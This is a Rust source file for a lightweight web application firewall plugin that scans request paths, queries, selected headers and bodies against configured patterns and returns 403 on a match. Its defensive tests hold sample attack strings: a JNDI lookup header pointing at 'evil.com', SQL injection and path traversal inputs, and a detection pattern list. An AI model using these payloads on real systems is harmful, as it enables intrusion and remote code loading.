mod engine;

use aurora_engine::{Action, HeaderKey, L7Request, LocalResponse};
use serde::{Deserialize, Serialize};

use crate::capability::{AccessLevel, PluginCapability, SupportedProtocols};
use crate::config::PluginConfig;
use crate::error::PluginError;
use crate::ingress::PreRoutePlugin;

pub use engine::{MAX_BODY_SCAN_BYTES, WafEngine};
use engine::ScanContext;

const KEY_CONTENT_TYPE: HeaderKey = HeaderKey::from_static("content-type");
const FORM_URLENCODED: &[u8] = b"application/x-www-form-urlencoded";
const BLOCKED_BODY: &[u8] = br#"{"error":"waf_blocked"}"#;

const DEFAULT_INSPECT_HEADERS: &[&str] = &[
    "user-agent",
    "cookie",
    "referer",
    "x-forwarded-for",
];

fn default_inspect_headers() -> Vec<String> {
    DEFAULT_INSPECT_HEADERS.iter().map(|&s| s.to_string()).collect()
}

const fn default_max_body_bytes() -> usize {
    MAX_BODY_SCAN_BYTES
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WafLiteConfig {
    #[serde(default)]
    pub patterns: Vec<String>,
    #[serde(default = "default_inspect_headers")]
    pub inspect_headers: Vec<String>,
    #[serde(default = "default_max_body_bytes")]
    pub max_body_bytes: usize,
}

impl Default for WafLiteConfig {
    fn default() -> Self {
        Self {
            patterns: Vec::new(),
            inspect_headers: default_inspect_headers(),
            max_body_bytes: MAX_BODY_SCAN_BYTES,
        }
    }
}

pub fn validate_waf_lite_config(
    plugin_id: &str,
    config_val: &serde_json::Value,
) -> Result<WafLiteConfig, PluginError> {
    let mut cfg: WafLiteConfig = serde_json::from_value(config_val.clone()).map_err(|e| {
        PluginError::Config(format!(
            "Plugin '{plugin_id}' has invalid waf_lite config: {e}"
        ))
    })?;

    if cfg.max_body_bytes > MAX_BODY_SCAN_BYTES {
        return Err(PluginError::Config(format!(
            "Plugin '{plugin_id}': max_body_bytes ({}) exceeds limit ({MAX_BODY_SCAN_BYTES})",
            cfg.max_body_bytes
        )));
    }

    cfg.patterns = normalize_list(plugin_id, "patterns", &cfg.patterns)?;
    cfg.inspect_headers = normalize_list(plugin_id, "inspect_headers", &cfg.inspect_headers)?;
    Ok(cfg)
}

fn normalize_list(
    plugin_id: &str,
    field: &str,
    items: &[String],
) -> Result<Vec<String>, PluginError> {
    let mut out = Vec::with_capacity(items.len());
    for item in items {
        let lower = item.trim().to_ascii_lowercase();
        if lower.is_empty() {
            return Err(PluginError::Config(format!(
                "Plugin '{plugin_id}': {field} cannot contain empty entries"
            )));
        }
        out.push(lower);
    }
    out.sort_unstable();
    out.dedup();
    Ok(out)
}

#[inline]
fn is_form_urlencoded(content_type: Option<&[u8]>) -> bool {
    let Some(ct) = content_type else {
        return false;
    };
    let trimmed = ct.trim_ascii_start();
    trimmed.len() >= FORM_URLENCODED.len()
        && trimmed[..FORM_URLENCODED.len()].eq_ignore_ascii_case(FORM_URLENCODED)
}

pub struct WafLitePlugin {
    id: String,
    engine: WafEngine,
    inspect_headers: Box<[HeaderKey]>,
    max_body_bytes: usize,
}

impl WafLitePlugin {
    pub fn from_config(config: &PluginConfig) -> Result<Self, PluginError> {
        let cfg = validate_waf_lite_config(&config.id, &config.config)?;
        Self::try_from_validated(&config.id, cfg)
    }

    pub fn try_new(id: impl Into<String>, patterns: Vec<String>) -> Result<Self, PluginError> {
        let id_str = id.into();
        let normalized = normalize_list(&id_str, "patterns", &patterns)?;
        Self::try_from_validated(
            &id_str,
            WafLiteConfig {
                patterns: normalized,
                ..Default::default()
            },
        )
    }

    fn try_from_validated(id: &str, cfg: WafLiteConfig) -> Result<Self, PluginError> {
        let engine = WafEngine::compile(&cfg.patterns)?;
        let inspect_headers = cfg
            .inspect_headers
            .iter()
            .map(|h| HeaderKey::from_bytes(h.as_bytes()))
            .collect::<Vec<_>>()
            .into_boxed_slice();
        Ok(Self {
            id: id.to_string(),
            engine,
            inspect_headers,
            max_body_bytes: cfg.max_body_bytes,
        })
    }

    #[inline(always)]
    fn blocked() -> Action {
        Action::Respond(LocalResponse::from_static(403, BLOCKED_BODY))
    }
}

impl PreRoutePlugin for WafLitePlugin {
    #[inline(always)]
    fn id(&self) -> &str {
        &self.id
    }

    #[inline(always)]
    fn task_weight(&self) -> u8 {
        0
    }

    fn on_request(&self, req: &mut L7Request<'_>) -> Action {
        if self.engine.is_empty() {
            return Action::Continue;
        }

        if self.engine.matches(req.path, ScanContext::Path) {
            return Self::blocked();
        }
        if !req.query.is_empty() && self.engine.matches(req.query, ScanContext::Query) {
            return Self::blocked();
        }

        for key in self.inspect_headers.iter() {
            for val in req.headers.get_all(key) {
                if self.engine.matches(val, ScanContext::Header) {
                    return Self::blocked();
                }
            }
        }

        if self.max_body_bytes > 0 && !req.body.is_empty() {
            let cap = req.body.len().min(self.max_body_bytes);
            let ctx = if is_form_urlencoded(req.headers.get(&KEY_CONTENT_TYPE)) {
                ScanContext::FormBody
            } else {
                ScanContext::RawBody
            };
            if self.engine.matches(&req.body[..cap], ctx) {
                return Self::blocked();
            }
        }

        Action::Continue
    }

    fn capability(&self) -> PluginCapability {
        let body_access = if self.engine.is_empty() || self.max_body_bytes == 0 {
            AccessLevel::None
        } else {
            AccessLevel::Read
        };
        PluginCapability::new(AccessLevel::Read, body_access)
    }

    fn supported_protocols(&self) -> SupportedProtocols {
        SupportedProtocols::ALL_HTTP
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use aurora_engine::{HeaderView, HttpMethod, HttpVersion};
    use serde_json::json;

    fn make_req<'a>(uri: &'a str, body: &'a [u8]) -> L7Request<'a> {
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));
        let mut req = L7Request::new(
            HttpMethod::Post,
            path.as_bytes(),
            HttpVersion::Http11,
            HeaderView::empty(),
            body,
        );
        req.query = query.as_bytes();
        req
    }

    #[test]
    fn config_validation() {
        let cfg = validate_waf_lite_config(
            "waf",
            &json!({"patterns": ["  UNION SELECT ", "union select", "../"]}),
        )
        .unwrap();
        assert_eq!(cfg.patterns, vec!["../", "union select"]);
        assert_eq!(cfg.max_body_bytes, MAX_BODY_SCAN_BYTES);
        assert!(validate_waf_lite_config("waf", &json!({"patterns": ["   "]})).is_err());
        assert!(validate_waf_lite_config("waf", &json!({"max_body_bytes": 65536})).is_err());
        assert!(validate_waf_lite_config("waf", &json!({"unknown": 1})).is_err());
    }

    #[test]
    fn request_inspection() {
        let plugin = WafLitePlugin::from_config(&PluginConfig {
            id: "waf".into(),
            kind: "waf_lite".into(),
            config: json!({"patterns": ["../", "union select", "<script", "${jndi:"]}),
        })
        .unwrap();

        let mut req_path = make_req("/assets/..%5csecret", &[]);
        assert!(matches!(plugin.on_request(&mut req_path), Action::Respond(r) if r.status == 403));

        let mut req_hdr = make_req("/ok", &[]);
        req_hdr.headers.insert("user-agent", b"${jndi:ldap://evil.com/x}");
        assert!(matches!(plugin.on_request(&mut req_hdr), Action::Respond(r) if r.status == 403));

        let mut req_form = make_req("/login", b"q=1+UNION+SELECT+1");
        req_form
            .headers
            .insert("content-type", b"application/x-www-form-urlencoded; charset=utf-8");
        assert!(matches!(plugin.on_request(&mut req_form), Action::Respond(r) if r.status == 403));

        let mut big = vec![b'A'; 40_000];
        big[35_000..35_007].copy_from_slice(b"<script");
        let mut req_big = make_req("/upload", &big);
        assert!(plugin.on_request(&mut req_big).is_continue());

        let no_body = WafLitePlugin::from_config(&PluginConfig {
            id: "waf_head".into(),
            kind: "waf_lite".into(),
            config: json!({"patterns": ["../"], "max_body_bytes": 0}),
        })
        .unwrap();
        assert_eq!(no_body.capability().payload, AccessLevel::None);
    }
}
